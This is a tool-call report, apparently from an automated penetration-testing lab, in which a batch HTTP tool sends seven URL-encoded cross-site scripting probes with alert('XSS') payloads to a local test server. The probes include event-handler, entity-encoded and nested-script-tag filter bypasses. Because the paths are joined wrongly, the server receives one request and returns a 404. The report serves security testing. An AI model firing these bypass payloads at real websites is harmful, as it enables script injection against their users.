# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: bypass_payload_probes_7
- **Call ID**: 3IyziIou4Z4AmmPpgFiFSwWashC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32836
concurrent: 4
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: \n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B\n/page?name=%22%3E%3Csvg%20onload%3Dalert%60XSS%60%3E\n/page?name=%22%3E%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B\n/page?name=%22%3E%3Csvg%20onload%3Dalert%60XSS%60%3E\n/page?name=%22%3E%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3318958439.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E\n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B\n/page?name=%22%3E%3Csvg%20onload%3Dalert%60XSS%60%3E\n/page?name=%22%3E%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:28:42 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=%22%3E%3Cimg%20src%3Dx%20onerror...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
